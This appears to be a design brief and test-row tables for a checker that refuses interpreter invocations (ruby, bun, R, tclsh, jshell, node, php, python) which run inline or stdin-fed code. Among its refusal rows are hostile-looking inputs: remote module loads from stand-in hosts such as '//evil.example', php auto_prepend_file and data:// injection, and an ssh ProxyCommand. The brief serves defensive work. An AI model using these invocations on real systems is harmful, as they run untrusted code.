- **ruby.** Source: ruby/ruby 7d4cb932e33b, `ruby.c`.
  - Short letters (`proc_options`, `:1560-1760`): `-e` takes the rest or the next word as code (`:1657-1663`). `-r`
    (`:1665-1674`), `-I` (`:1726-1734`), `-E` (`:1710-1715`), and `-C`/`-X` (`:1692-1700`, a folder) take the rest
    or the next word. `F`, `i`, `x`, `0`, `W` and `K` take only attached text. An unknown letter raises an error
    (`:1748-1766`).
  - Long options (`proc_long_options`, `:1424-1550`): matched exactly, with `=` or the next word as the value
    (`need_argument`, `:1429-1432`). `--enable`, `--disable`, `--encoding`, `--internal-encoding`,
    `--external-encoding`, `--parser`, `--source-encoding`, `--backtrace-limit` and `--crash-report` take the next
    word. `--dump` takes only `=`. `--debug`, `--yjit` and `--zjit` take an optional attached value. `--enable-x`,
    `--disable-x`, `--debug-x`, `--yjit-x` and `--zjit-x` carry their value after a hyphen (`allow_hyphen`).
    `--copyright`, `--version`, `--verbose`, `--jit`, `--yydebug` and `--help` are flags. An unknown name is an
    error.
  - **Fail-opens today:** ruby's entry has no `ValuedLong`, so `ruby --encoding utf-8 -e 'code'` reads `utf-8` as
    the script and is allowed. `-X` is missing from `Valued`, so `ruby -X /tmp -e 'code'` is allowed.
  - **Design:** `Valued: "IrCEX"`. `ValuedLong` gets the nine above. `KnownLong` gets the flags plus `--dump`,
    `--debug`, `--yjit` and `--zjit`. `ClosedLong: true`, and a word starting with `--enable-`, `--disable-`,
    `--debug-`, `--yjit-` or `--zjit-` counts as known (new field `KnownLongPrefixes`, ruby only). The attached-only
    letters stay read as letters, as today, so `-Fe` stays refused: an over-refusal kept, since changing it would
    loosen the check. ruby reads a script from stdin only with no script or `-`, which is already refused. `-n` and
    `-p` wrap the script's own code. `-r` names a library, which is code from a file.
- **bun.** Source: oven-sh/bun c24943ad0fae, `src/runtime/cli/Arguments.rs` (the `parse_param!` tables:
  `BASE_PARAMS_` `:136`, `TRANSPILER_PARAMS_` `:165`, `RUNTIME_PARAMS_` `:210`, `AUTO_OR_RUN_PARAMS` `:392`,
  `AUTO_PARAMS` `:431`, `RUN_PARAMS` `:635`) and `src/runtime/cli/mod.rs` (the root commands, `:760-905`).
  - **`exec` and `repl` (fail-open today):**
    - `bun exec '<script>'` runs its argument as a Bun Shell script (`exec_command.rs:6`, `positionals[1]`), so
      `bun exec 'echo {{x}}'` is allowed today (`exec` is read as the script name).
    - `bun repl` reads stdin, as `--interactive` does (`Arguments.rs:236`, "Start a Node.js-compatible REPL").
    - **Design:** bun's first positional word is its subcommand. `exec` and `repl` are refused as inline code. `x`
      is checked as `bunx` is: an untrusted wrapper, every later checked word. A file name is a script.
    - **`run` (GLM r6 I2):** after `run`, the scan goes on with bare bun's option rules (`RUN_PARAMS`, `:635-640`,
      include `-e`/`--eval` and `--interactive`). `-` is refused: `bun run -` reads the script from stdin
      (`run_command.rs:2358-2361`). `bun run --interactive` starts the REPL (`mod.rs:1304-1313`), and
      `bun run -e …` is inline code. Its first other word is a script or a `package.json` script, both of which are
      files. Other subcommands (`install`, `test`, `build`, …) run code from
      files and packages, as `npm` does in `run`.
  - **Options:**
    - `Inline: "ep"` (`-i` is auto-install, `:284`, not a REPL) and
      `InlineLong: ["--eval", "--print", "--interactive"]`.
    - `Inline` gains `d`, and `InlineLong` gains `--define` (round 10, MiMo r9 M-1): `-d`/`--define` is refused as
      inline code, as stated below. So `d` is not in `Valued` (`Valued: "rluF"`), and `--define` is in no valued list.
      Row Y60.
    - `Valued: "rluF"`, and `ValuedLong` and `KnownLong` generated from `RUN_PARAMS` and `AUTO_PARAMS` (the groups at
      `:136-430` and `:626-640`). The lists are generated mechanically (round 8). Every `parse_param!` spec in those
      groups is read: `<…>` is valued (the next word or after `=`), `<…>?` is an optional value and treated as a flag
      (attached only), and a spec without `<…>` is a flag. bun has no aliases outside the specs' `-x, --name`
      pairs. The generated lists (GLM r6 I6):
      - The counts below are reproduced by the generator over the cited line ranges with commented-out lines skipped
        (57 valued, 70 flags, 6 optional, before `-d`/`--define` moves to `Inline`). GLM r9 M1 counted 56 and 69; the
        names in each list were re-matched against the source one by one, with no extra and no missing name.
      - **valued (53; 57 as generated, less `-d`, `--define`, `--jsx-factory` and `--jsx-fragment`, which moved to `Inline`/`InlineLong`):** `--aot-checked --aot-decode-crash-report --aot-graph-fd --breakpoint-resolve --conditions --console-depth
        --cpu-prof-dir --cpu-prof-interval --cpu-prof-name --cron-period --cron-title --cwd --disable-warning
        --dns-result-order --drop --elide-lines --env-file --eval --extension-order --feature --fetch-preconnect
        --filter --heap-prof-dir --heap-prof-interval --heap-prof-name --import --install --jsx-import-source
        --jsx-runtime --loader --main-fields --max-http-header-size --origin --port --preload --print
        --redirect-warnings --require --shell --stack-trace-limit --title --trace-event-categories
        --trace-event-file-pattern --tsconfig-override --unhandled-rejections --user-agent --watch-kill-signal
        -F -e -l -p -r -u`;
      - **an optional value, a flag here:** `--config --disallow-code-generation-from-strings --inspect --inspect-brk
        --inspect-wait -c`;
      - **flags (70):** `--aot --aot-allow-code-from-disk --aot-build-id --aot-huge-heap --bun --check
        --cpu-prof --cpu-prof-md --debug-aot --experimental-http2-fetch --experimental-http3-fetch
        --experimental-stream-iter --expose-gc --expose-internals --heap-prof --heap-prof-md --help --hot --if-present
        --ignore-dce-annotations --insecure-http-parser --interactive --jsx-side-effects --no-addons --no-clear-screen
        --no-deprecation --no-env-file --no-exit-on-error --no-ffi-cc --no-install --no-macros --no-orphans
        --no-warnings --parallel --pending-deprecation --prefer-latest --prefer-offline --preserve-symlinks
        --preserve-symlinks-main --redis-preconnect --revision --sequential --silent --smol --sql-preconnect
        --throw-deprecation --tls-max-v1.2 --tls-max-v1.3 --tls-min-v1.0 --tls-min-v1.1 --tls-min-v1.2
        --tls-min-v1.3 --trace-deprecation --trace-env --trace-env-js-stack --trace-env-native-stack
        --trace-events-enabled --trace-exit --trace-warnings --use-bundled-ca --use-openssl-ca --use-system-ca
        --version --watch --workspaces --zero-fill-buffers -b -h -i -v`. (`--all` is commented out at c24943ad0fae,
        `Arguments.rs:421`, so it is left out; GLM r8 M-7.)
      - `-e`/`--eval`, `-p`/`--print` and `--interactive` stay inline before their arity matters. `-d`/`--define`
        is refused: bun parses its values as JSON (`Arguments.rs:178`), so this is an over-refusal, kept fail closed
        (GLM r10 M4). A spec with
      `<…>` is valued. A spec with `<…>?` (an optional value, such as `--config`, `--inspect`) is read as a flag:
      if bun did take the next word, the scan would only check one word more. `ClosedLong: true`.
    - The code-file allow-list applies to `-r`/`--preload`, `--require` and `--import` alike, since `--import` is an
      alias of `--preload` (`Arguments.rs:241-242`; GLM r6 Minor 7).
    - **Fail-open today:** `bun --env-file .env -e 'code'` reads `.env` as the script.
- **Rscript.** Source: wch/r-source 36ee6ce05446, `src/unix/Rscript.c:302-335`.
  - Rscript reads `-e EXPR` (code) and passes every `--` word before the file to R. Its own options are only
    `--verbose` and `--default-packages=LIST`.
  - R's `--file=FILE` names R's input (`Rscript.c:346` adds its own after the user's), so a caller's `--file=` could
    name stdin.
  - **Design:** a `--file` or `--file=…` word is refused, and so is `--interactive` before the file (round 8; GLM r7
    I-2). `Rscript.c:318-334` copies it to R before Rscript's own `--file=`, and R's `system.c:451-453` then sets
    `force_interactive` and stops reading its options, so R runs its console on stdin. `-e` stays inline. `-` stays an input path. Whether R
    honours the caller's `--file=` or Rscript's own later one doesn't matter: the refusal holds either way (GLM r6
    Minor 10).
- **R** (GLM r6 I5). Same source tree, `src/unix/system.c` (R's command line).
  - R itself gets an entry (key `r`; today only `rscript` has one): `Inline: "e"`, `ScriptOption: "f"`, and
    `--file=…` read as the script option.
  - R takes its script only from `-f`/`--file`. A plain word is not a script (R prints "ARGUMENT … __ignored__" and
    reads stdin). So an `R` with no `-f`, no `--file` and no `-e` is refused with the stdin reason.
  - The script option's value is refused when `IsInputPath` holds.
  - `--interactive` before `-f`/`--file` is refused with the stdin reason (`system.c:451-453`: it stops R's option
    loop, so a later `-f` is never read). After `-f` it is harmless (`:414`), but the check refuses it anywhere
    before `--args`, fail closed.
- **tclsh, wish.** Source: tcltk/tcl ca997eb7dcf3, `generic/tclMain.c:323-345`, and tcltk/tk 3815bc3192ef,
  `generic/tkMain.c:249-266`.
  - The script is `argv[1]` only when it doesn't start with `-`, or `argv[3]` after `-encoding NAME`. Any other
    first word starting with `-` means no script, and the interactive loop reads stdin (`tclMain.c:434-460`). wish's
    Tk options (`-display`, `-geometry`, `-name`, `-sync`, `-use`, `-visual`, `-colormap`, `tkWindow.c:3232-3244`)
    don't change that.
  - **Fail-open today:** `tclsh -x ./s.tcl {{x}}` and `wish -geometry 1x1 ./s.tcl` are allowed today, because `run`
    takes the first non-option word as the script.
  - **Design:** for tclsh and wish, a first argument that starts with `-` is refused with the stdin reason. The one
    exception is exactly `-encoding` with at least two words after it, where the third word doesn't start with `-`
    (`tclMain.c:332-333`, `tkMain.c:256-257`, `'-' != argv[3][0]`; GLM r6 I1). Then the third word is the script.
    A first word holding `{` is not judged before substitution, as in Task 2 (MiMo r10 Minor 3). Neither is a third
    word holding `{`: `-encoding` itself must be literal.
- **jshell.** Source: openjdk/jdk 9af29f823dfd, `jdk.jshell/.../resources/l10n.properties:203-252`
  (`jshell <option>... <load-file>...`).
  - The load files run first, and then the interactive session reads stdin unless a file ends with `/exit`, which
    the check can't see. `--startup <file>` replaces the startup definitions.
  - **Fail-open today:** `jshell ./x.jsh {{x}}` is allowed.
  - **Design:** jshell is refused in every form, as `cmd` is: `'jshell' reads code from stdin after its load files`
    plus `WayOut`.

With these, Task 4's class has no named residual.

### Rows (`InlineCodeBlockTests`; each refused row was allowed today, by trace, except the pins: Y21 `php -a`, Y28's `osascript -i`, Y33's `bun --interactive`, Y39's `jshell --no-startup`, Y53 and Y57 are refused today with the no-script or inline reason and pin that this brief keeps them refused; GLM r9 M3)

Refused:

| Row | argv | Reason fragment |
|---|---|---|
| Y1 | `["python3", "-m", "code"]` | "standard-library module" |
| Y2 | `["python3", "-mcode"]` | as Y1 |
| Y3 | `["python3", "-m", "timeit", "print('{{x}}')"]` | as Y1 |
| Y4 | `["python3", "-m", "pdb", "./x.py", "{{x}}"]` | as Y1 |
| Y5 | `["python3", "-m", "asyncio"]` | as Y1 |
| Y6 | `["python3", "-m", "cProfile", "-m", "code"]` | as Y1 (`cProfile` itself) |
| Y7 | `["python3", "-m", "runpy", "code"]` | as Y1 |
| Y8 | `["python3", "-m", "idlelib", "-c", "print('{{x}}')"]` | as Y1 |
| Y9 | `["pypy3", "-m", "code"]` and `["python3.12", "-m", "code"]` | as Y1 |
| Y10 | `["python3", "-i", "./x.py", "{{x}}"]` | "runs inline code" |
| Y11 | `["python3", "--check-hash-based-pycs", "always", "-c", "print('{{x}}')"]` | "runs inline code" |
| Y12 | `["python3", "--check-hash", "always", "./x.py"]` | "an option tswap doesn't know" |
| Y13 | `["node", "--import", "data:text/javascript,console.log('{{x}}')", "./x.js"]` | "names code the check can't read" |
| Y14 | `["node", "--import=DATA:text/javascript,console.log('{{x}}')", "./x.js"]` | as Y13 |
| Y15 | `["node", "--experimental-loader", "./l.mjs", "-e", "console.log('{{x}}')"]` | "runs inline code" |
| Y16 | `["node", "-i", "./x.js", "{{x}}"]` | "runs inline code" |
| Y17 | `["node", "--env-file", ".env", "-e", "console.log('{{x}}')"]` | "runs inline code" |
| Y18 | `["perl", "-Mstrict;print q({{x}})", "./x.pl"]` | "runs inline code" |
| Y19 | `["perl", "-M", "strict;print q({{x}})", "./x.pl"]` | as Y18 |
| Y20 | `["perl", "-d", "./x.pl", "{{x}}"]` and `["perl", "-d:Foo;print 1", "./x.pl"]` | "runs inline code" |
| Y21 | `["php", "-a"]` | "runs inline code" |
| Y22 | `["php", "--run", "echo '{{x}}';"]` | "runs inline code" |
| Y23 | `["php", "-S", "0:8000", "-r", "echo '{{x}}';"]` | "runs inline code" |
| Y24 | `["php", "--php-ini", "x.ini", "-r", "echo '{{x}}';"]` | "runs inline code" |
| Y25 | `["lua", "-i", "./x.lua", "{{x}}"]` | "runs inline code" |
| Y26 | `["julia", "-i", "./x.jl", "{{x}}"]` | "runs inline code" |
| Y27 | `["julia", "-O", "3", "-e", "println(\"{{x}}\")"]` | "runs inline code" |
| Y28 | `["osascript", "-i"]` and `["expect", "-i", "./x.exp", "{{x}}"]` | "runs inline code" |
| Y29 | `["ruby", "--encoding", "utf-8", "-e", "puts '{{x}}'"]` | "runs inline code" |
| Y40 | `["php", "-f", "/dev/stdin", "{{x}}"]`, `["php", "-f/dev/stdin", "{{x}}"]`, `["php", "--file=/dev/stdin", "{{x}}"]`, `["php", "-F", "-", "{{x}}"]` (GLM r5 C-1, r6 Minor 6) | "reads code from stdin" |
| Y47 | `["tclsh", "-encoding", "utf-8", "-x", "./s.tcl", "{{x}}"]` and the `wish` twin (GLM r6 I1) | "reads code from stdin" |
| Y48 | `["bun", "run", "-"]`, `["bun", "run", "--interactive"]`, `["bun", "run", "-e", "console.log('{{x}}')"]` (GLM r6 I2) | "reads code from stdin" / "runs inline code" |
| Y49 | `["expect", "-D", "1", "./x.exp", "{{x}}"]` (GLM r6 I3) | "runs inline code" |
| Y50 | `["R", "-e", "cat('{{x}}')"]`, `["R", "-f", "/dev/stdin"]`, `["R", "--file=/dev/stdin", "./x.R"]`, `["R", "./x.R", "{{x}}"]` (GLM r6 I5) | "runs inline code" / "reads code from stdin" |
| Y51 | `["node", "--entry-url", "file:///dev/stdin"]` | "names code the check can't read" |
| Y54 | `["Rscript", "--interactive", "./x.R", "{{x}}"]` and `["R", "--interactive", "-f", "./x.R"]` (GLM r7 I-2) | "reads code from stdin" |
| Y55 | `["julia", "--bug-report", "rr", "./x.jl"]` | "runs inline code" |
| Y56 | `["php", "--", "./x.php", "{{x}}"]` (`--` with no script option: stdin) | "reads code from stdin" |
| Y57 | `["python3", "-x", "-c", "print('{{x}}')"]` (`-x` is a flag) | "runs inline code" |
| Y58 | `["julia", "-g", "2", "-e", "println(\"{{x}}\")"]` and `["julia", "-g", "-e", "println(\"{{x}}\")"]` | "runs inline code" |
| Y59 | `["php", "-z", "-r", "echo '{{x}}';"]`, `["php", "-z./ext.so", "./x.php", "{{x}}"]` and `["php", "--zend-extension=./ext.so", "./x.php"]` (MiMo r9 I-1) | "runs inline code" |
| Y61 | `["expect", "-b", "./x.exp", "-c", "puts {{x}}"]` (MiMo r10 I2) | "runs inline code" |
| Y62 | php: `["php", "-d", "auto_prepend_file=php://stdin", "./x.php"]`, `["php", "-dauto_prepend_file=php://stdin", "./x.php"]`, `["php", "--define=auto_prepend_file=php://stdin", "./x.php"]`, `["php", "-d", "allow_url_include=1", "-d", "auto_prepend_file=data://text/plain,<?php echo 1;", "./x.php"]`, `["php", "-f", "php://stdin"]`, `["php", "-c", "phar://x.phar/php.ini", "./x.php"]`, `["php", "-d", "auto_prepend_file=/dev/stdin", "./x.php"]` (attached and long forms too), `["php", "-nz./ext.so", "./x.php"]` | every `-d` row: "a php setting tswap doesn't allow"; `-f php://stdin` and `-c phar://…`: "names code the check can't read"; `-nz./ext.so`: "runs inline code" |
| Y63 | node: `["node", "--import", "https://x.example/m.mjs", "./x.js"]`, `["node", "--require=http://x.example/m.js", "./x.js"]`; bun: `["bun", "--preload", "https://x.example/p.ts", "./x.ts"]`; ruby: `["ruby", "-r", "http://x.example/l.rb", "./x.rb"]`; julia: `["julia", "-L", "https://x.example/l.jl", "./x.jl"]`; bash: `["bash", "--rcfile", "php://stdin", "-i", "./x.sh"]`; R: `["R", "-f", "http://x.example/x.R"]`; expect: `["expect", "-f", "data:,puts 1"]` | "names code the check can't read" |
| Y64 | `["csh", "--c", "echo {{x}}"]` and `["tcsh", "--c", "echo {{x}}"]` (GLM r10 M2) | "an option tswap doesn't know" |
| Y65 | php `-x=value` (GLM r11 I3): `["php", "-f=/dev/stdin", "{{x}}"]`, `["php", "-F=/dev/stdin"]`, `["php", "-c=/dev/stdin", "./x.php"]`: "reads code from stdin"; `["php", "-d=auto_prepend_file=/dev/stdin", "./x.php"]`: "a php setting tswap doesn't allow" | as listed |
| Y66 | `["python3", "-X", "presite=code", "./x.py"]` and `["python3", "-Xpresite=code", "./x.py"]` | "standard-library module" |
| Y67 | php `-d` (GLM r11 I2, GLM r12 C1/I1, MiMo r12 I-1), each "a php setting tswap doesn't allow": `["php", "-d", "auto_prepend_file = php://stdin", "./x.php"]`, `["php", "-d", "auto_prepend_file=\"/dev/stdin\"", "./x.php"]`, `["php", "-d", " AUTO_PREPEND_FILE =/dev/stdin", "./x.php"]`, `["php", "-d", "auto_prepend_file=./pre.php", "./x.php"]`, `["php", "-d", "x=1\nauto_prepend_file=/dev/stdin", "./x.php"]` (Y71), `["php", "-d", "x=1\rauto_prepend_file=/dev/stdin", "./x.php"]` (Y72), `["php", "--define=x=1\nauto_append_file=/dev/stdin", "./x.php"]` (Y73), `["php", "-d", "opcache.enable_cli=1", "-d", "opcache.preload=/dev/stdin", "./x.php"]` (Y74), `["php", "-d", "zend_extension=./ext.so", "./x.php"]` and `["php", "--define=extension=./ext.so", "./x.php"]` (Y75), `["php", "-d", "a b=1", "./x.php"]` (Y76), `["php", "-d", "memory_limit=1G;x", "./x.php"]` (Y77) | as listed |
| Y68 | node (GLM r11 I4, MiMo r11 I1/I2): `["node", "--import", " data:text/javascript,1", "./x.js"]`, `["node", "--import", "data:\ntext/javascript,1", "./x.js"]`, `["node", "--import", "file://localhost/dev/stdin", "./x.js"]`, `["node", "--import", "file:///dev/%73tdin", "./x.js"]`, `["node", "--require", "file:///opt/m.js", "./x.js"]`, `["node", "--require", "file://file:///dev/stdin", "./x.js"]`, `["bun", "--preload", "file://localhost/dev/stdin", "./x.ts"]` | "names code the check can't read" |
| Y69 | node settings (GLM r11 I5, MiMo r11 I2): `["node", "--config-file=/dev/stdin", "./x.js"]`, `["node", "--test", "--test-global-setup", "/dev/stdin", "./x.test.js"]`, `["node", "--openssl-config", "/dev/stdin", "./x.js"]`, `["node", "--snapshot-blob", "/dev/stdin", "./x.js"]`: "reads code from stdin"; `["node", "--test", "--test-reporter", "data:text/javascript,1", "./x.test.js"]`: "names code the check can't read"; `["bun", "--jsx-factory", "console.log", "./x.tsx"]`: "runs inline code" | as listed |
| Y70 | percent-encoded: `["node", "--import", "./m%2Ejs", "./x.js"]` | "names code the check can't read" |
| Y78 | `["python3", "-Xpresite=mytool", "-c", "print('{{x}}')"]` (the scan continues: `-c` decides), `["python3", "-X", "presite=code:interact", "./x.py"]` (a `:` call) | "runs inline code" |
| Y79 | `["node", "--import", "//evil.example/m.mjs", "./x.js"]`, `["ruby", "-r", "//evil.example/l.rb", "./x.rb"]` (MiMo r12 I-2) | "names code the check can't read" |
| Y80 | `["node", "--experimental-config-file", "package.json", "-e", "console.log('{{x}}')"]` (GLM r13 I-1) | "an option tswap doesn't know" |
| Y60 | `["bun", "-d", "X=1", "./x.ts"]` and `["bun", "--define", "X=1", "./x.ts"]` (MiMo r9 M-1) | "runs inline code" |
| Y41 | `["php", "-d", "auto_prepend_file=/dev/stdin", "./x.php", "{{x}}"]` and `["php", "-c", "/dev/stdin", "./x.php", "{{x}}"]` | `-d`: "a php setting tswap doesn't allow"; `-c`: "reads code from stdin" |
| Y42 | `["node", "--cpu-prof-dir", "./x.js"]` (GLM r5 I-1: `./x.js` is the folder, so there is no script and node reads stdin), plus a `CommandTests` row running it with `--env X={{x}}`. That row asserts a non-zero exit, that stderr contains
"with no script file", and that the secret's value appears in neither stream. It is refused before substitution, so
`RunWithFlagAndCodeTokens` doesn't apply (MiMo r7 M-7). | "reads code from stdin" (`'node' with no script file`) |
| Y43 | `["node", "--entry-url", "data:text/javascript,console.log('{{x}}')"]` (GLM r5 I-2) | "names code the check can't read" |
| Y44 | `["node", "--import", "/dev/stdin", "./x.js", "{{x}}"]` and `["node", "--env-file", "/dev/stdin", "./x.js", "{{x}}"]`: "reads code from stdin"; `["node", "--require", "file:///dev/stdin", "./x.js", "{{x}}"]`: "names code the check can't read" (GLM r12 M1) | as listed |
| Y45 | `["julia", "-L", "/dev/stdin", "./x.jl", "{{x}}"]` and `["julia", "--sysimage", "/proc/self/fd/0", "./x.jl"]` | "reads code from stdin" |
| Y46 | `["ruby", "-r", "/dev/stdin", "./x.rb", "{{x}}"]` and `["bun", "--preload", "/dev/fd/0", "./x.ts", "{{x}}"]` | "reads code from stdin" |
| Y30 | `["ruby", "-X", "/tmp", "-e", "puts '{{x}}'"]` | "runs inline code" |
| Y31 | `["ruby", "--encodin", "utf-8", "./x.rb"]` | "an option tswap doesn't know" |
| Y32 | `["bun", "exec", "echo {{x}}"]` | "runs inline code" |
| Y33 | `["bun", "repl"]` and `["bun", "--interactive"]` | "runs inline code" |
| Y34 | `["bun", "--env-file", ".env", "-e", "console.log('{{x}}')"]` | "runs inline code" |
| Y35 | `["bun", "x", "python3", "-c", "print('{{x}}')"]` | "runs inline code" (behind `x`, as `bunx`) |
| Y36 | `["bun", "--import", "data:text/javascript,console.log('{{x}}')", "./x.ts"]` | "names code the check can't read" |
| Y37 | `["Rscript", "--file=/dev/stdin", "./x.R", "{{x}}"]` | "reads code from stdin" |
| Y38 | `["tclsh", "-x", "./s.tcl", "{{x}}"]` and `["wish", "-geometry", "1x1", "./s.tcl"]` | "reads code from stdin" |
| Y39 | `["jshell", "./x.jsh", "{{x}}"]` and `["jshell", "--no-startup"]` | "reads code from stdin" |

Allowed:

| Row | argv |
|---|---|
| YL1 | `["python3", "-m", "venv", "./venv"]`, `["python3", "-m", "unittest", "tests.test_x"]` (and the existing `-m mytool`, `-mcalendar` rows) |
| YL2 | `["node", "--import", "./setup.mjs", "./x.js", "{{x}}"]`, `["node", "--no-warnings", "./x.js", "{{x}}"]`, `["node", "--env-file=.env", "./x.js", "{{x}}"]`, `["node", "--experimental-loader", "./l.mjs", "./x.js", "{{x}}"]` |
| YL3 | `["perl", "-Mstrict", "./x.pl", "{{x}}"]`, `["perl", "-MList::Util=sum,max", "./x.pl", "{{x}}"]` |
| YL4 | `["php", "--php-ini", "x.ini", "./x.php", "{{x}}"]` |
| YL11 | `["node", "--require", "C:\\x\\m.js", "./x.js", "{{x}}"]`, `["node", "--require", "c:/x/m.js", "./x.js", "{{x}}"]`, `["python3", "-m", "venv.__main__", "./v"]`, `["node", "--config-file", "./x.js", "{{x}}"]` (a flag: `./x.js` is the script), `["node", "--test", "--test-reporter", "spec", "./x.test.js"]` |
| YL13 | `["node", "--experimental-config-file=./c.json", "./x.js", "{{x}}"]`, `["python3", "-X", "presite=mytool", "./x.py", "{{x}}"]` (GLM r13 M-4) |
| YL12 | `["php", "-d", "memory_limit=512M", "./x.php", "{{x}}"]`, `["php", "-ddisplay_errors=0", "./x.php", "{{x}}"]` (the existing row's shape), `["php", "--define=date.timezone=Europe/Berlin", "./x.php"]`, `["php", "-d", "error_reporting=E_ALL", "./x.php"]` |
| YL10 | `["python3", "-x", "./x.py", "{{x}}"]`, `["node", "--stack-trace-limit=100", "./x.js", "{{x}}"]`, `["php", "-f", "./x.php", "--", "{{x}}"]` |
| YL9 | `["R", "-f", "./x.R", "--args", "{{x}}"]`, `["R", "--file=./x.R", "--args", "{{x}}"]`, `["node", "--inspect", "./x.js", "{{x}}"]`, `["node", "--no-deprecation", "./x.js", "{{x}}"]` |
| YL6 | `["ruby", "--encoding=utf-8", "./x.rb", "{{x}}"]`, `["ruby", "--enable-frozen-string-literal", "./x.rb", "{{x}}"]`, `["ruby", "-rjson", "./x.rb", "{{x}}"]` |
| YL7 | `["bun", "./x.ts", "{{x}}"]`, `["bun", "run", "deploy", "{{x}}"]`, `["bun", "--env-file", ".env", "./x.ts", "{{x}}"]`, `["bun", "install"]` |
| YL8 | `["Rscript", "--vanilla", "./x.R", "{{x}}"]`, `["tclsh", "-encoding", "utf-8", "./s.tcl", "{{x}}"]`, `["tclsh", "./s.tcl", "-x", "{{x}}"]` |
| YL5 | `["julia", "-O3", "./x.jl", "{{x}}"]`, `["julia", "--project", "./x.jl", "{{x}}"]`, `["julia", "--home", "/opt/julia/bin", "./x.jl", "{{x}}"]` |

Break it once:
- `-m` back to `EndsOptions`: Y1 to Y9 must fail.
- `PythonModuleAllowList` empty: YL1's `venv` and `unittest` rows, and the existing `-mcalendar` row, must fail.
- python `Inline` without `i`: Y10 must fail.
- python `ValuedLong` empty: Y11 must fail. python `ClosedLong` false: Y12 must fail.
- Drop the code-file allow-list: Y13 and Y14 must fail.
- node's `ValuedLong` without `--experimental-loader`: YL2's loader row must fail. With it, `ClosedLong` keeps Y15
  refused. node `Inline` without `i`: Y16 must fail.
- Drop perl's `-M`/`-m` value check: Y18 and Y19 must fail. perl `Inline` without `d`: Y20 must fail.
- php `Inline` without `a`: Y21 must fail. php `InlineLong` empty: Y22 must fail. php `Valued` without `S`: Y23 must
  fail.
- lua without `i`: Y25 must fail. julia without `i`: Y26 must fail. julia `O` back to `AttachedOnly`: Y27 must fail.
  julia's `ValuedLong` without `--home`: YL5's `--home` row must fail.
- osascript and expect without `i`: Y28 must fail.
- Drop the `InputValued`/`InputValuedLong` check: Y40, Y44, Y45 and Y46 must fail. Drop php's `-d` key allow-list:
  Y41's `-d` row must fail. Y44's `--require file:///dev/stdin` row is refused by the allow-list (`:`).
- node's lists from the headings instead of `node_options.cc` (`--cpu-prof-dir` a flag): Y42 must fail.
- `--entry-url`'s script word out of the allow-list: Y43 and Y51 must fail.
- julia's `O` consuming any next word: `InlineCodeBlockTests.cs:94` must fail (allowed).
- ruby's `ValuedLong` without `--encoding`: YL6's `--encoding=` row must fail. `ClosedLong` refuses it, and Y29 stays
  refused. ruby without `X`: Y30 must fail.
  ruby `ClosedLong` false: Y31 must fail.
- bun without the subcommand rule: Y32, Y33's `repl` row and Y35 must fail. bun's `ValuedLong` without `--env-file`:
  YL7's `--env-file` row must fail (`ClosedLong` refuses it); with it, Y34 is refused at `-e`.
- Drop the allow-list for bun's `--import`: Y36 must fail.
- Drop Rscript's `--file` rule: Y37 must fail.
- Drop the tclsh/wish first-word rule: Y38 must fail. Drop its `-encoding` exception: YL8's `-encoding` row must
  fail. Drop the third-word condition: Y47 must fail.
- bun `run` not scanned on: Y48 must fail. expect without `D`: Y49 must fail. No `r` entry: Y50 must fail.
- `--entry-url`'s script-URL check dropped: Y51 must fail.
- `--stack-trace-limit` back in the flag list: Y52 must fail. `--trace-events-enabled` back in the valued list: Y53
  must fail.
- Drop the R/Rscript `--interactive` rule: Y54 must fail.
- Drop the allow-list (stdin check only): Y62's stream-wrapper rows, Y63, Y68, Y70 and Y67's quoted rows must fail.
  Drop its drive-letter form: YL11's first two rows must fail. Strip `file://` again: Y68's `file:///opt/m.js` row
  must fail.
- php's `-d` key allow-list replaced by the old two-key blocklist: Y71-Y77 and Y67's `./pre.php` row must fail.
  Drop the value rule (key allow-list kept): Y77 must fail. Key compared without trimming or case-folding: YL12's
  rows still pass, and Y67's spaced and upper-case rows stay refused (fail closed). php's `=` after a short option
  not skipped: Y65 must fail.
- Drop the `//` rule: Y79 must fail.
- `-X presite` stopping the scan like `-m`: Y78's first row must fail. Drop the `:` rule: its second row must fail.
- A node code-or-settings option out of `InputValuedLong`: its Y69 row must fail. `--config-file` in the
  valued list: YL11's `--config-file ./x.js` row must fail. `--experimental-config-file` in the flag list: Y80 must
  fail. Its `=` form out of the attached forms: YL13 must fail.
- The `-X presite` module check dropped: Y66 must fail. expect `ScriptOption` back to `f`: Y61 must fail.
- Drop php's `--` rule: Y56 must fail. Drop php's `-z` refusal: Y59 must fail. bun `d` back in `Valued`: Y60 must
  fail. `x` added to python's `Valued`: Y57 must fail.
- julia's `g` consuming any next word: Y58's second row must fail. `--stack-trace-limit=` out of the attached forms:
  YL10's node row must fail.
- Drop the module check: C3 must fail. Drop the stdin-without-script refusal for node: Y42 and its `CommandTests`
  row must fail (MiMo r8 Minor 6).
- Drop jshell's refusal: Y39 must fail.

T68a rows: see the full re-trace in "Interaction with T68a".

## Interaction with T68a (merged, 101f663)

The broker's check runs `GetBlockedInvocation` first (`BrokerTemplatePolicy.cs:265`), so templates gain all three
tasks' refusals at load. T68a's own members read `WrapperValued` directly or through `WrapperTakesValue`
(`WrappedCommand`, `WrapperOptionsExplained`, rule F's chroot clause), and read the interpreter tables through
`OptionRegionExplained`, so the broker also gains the new valued entries. That is the intended direction. Every
T68a rule gives one shared message (`BrokerTemplatePolicy.cs:668-669`), so a row changes only when it starts or stops
loading, or when the earlier check now decides it first.

T68a keeps its own, narrower `WrapperZeroArgFlags`, which leaves sudo's `-e -i -s -l -v` out on purpose. This brief's
list is named `WrapperFlags` so the two don't collide: don't merge them.

**Every T68a row, re-traced from scratch against round 7's text** (`BrokerTemplateConfigTests` on `main` 101f663,
all 194 rows; GLM r6 C1: round 6's `InputValued` changed the probe's answer, and the earlier incremental trace went
stale). Eight rows change, each explained and sanctioned:

| Row | argv | After T69 | Change |
|---|---|---|---|
| R44 | `ssh -oProxyCommand={x} host` | Task 1's ssh `-o` key rule refuses it first: "runs a command" | **Standing sanction:** move it into `APlaceholderTheExistingCheckRefuses_KeepsItsMessage`, expected `"runs a command"` |
| R45 | `ssh -o ProxyCommand={x} host` | as R44 | as R44 |
| R65 | `ssh -- -p {port} host` | Task 1's `CheckSsh` refuses it first: "'ssh -p <command>' runs the command in a remote shell" | **Sanctioned (owner, 2026-12-02):** move it into `APlaceholderTheExistingCheckRefuses_KeepsItsMessage` (`:491-500`), expected `"runs the command in a remote shell"`, as R101 is |
| R70 | `sudo --chro {d} ./deploy.sh` | Task 2's closing rule refuses `--chro` first (an abbreviation) | **Sanctioned (owner, 2026-12-02):** the same move, expected `"has an option tswap doesn't know"` |
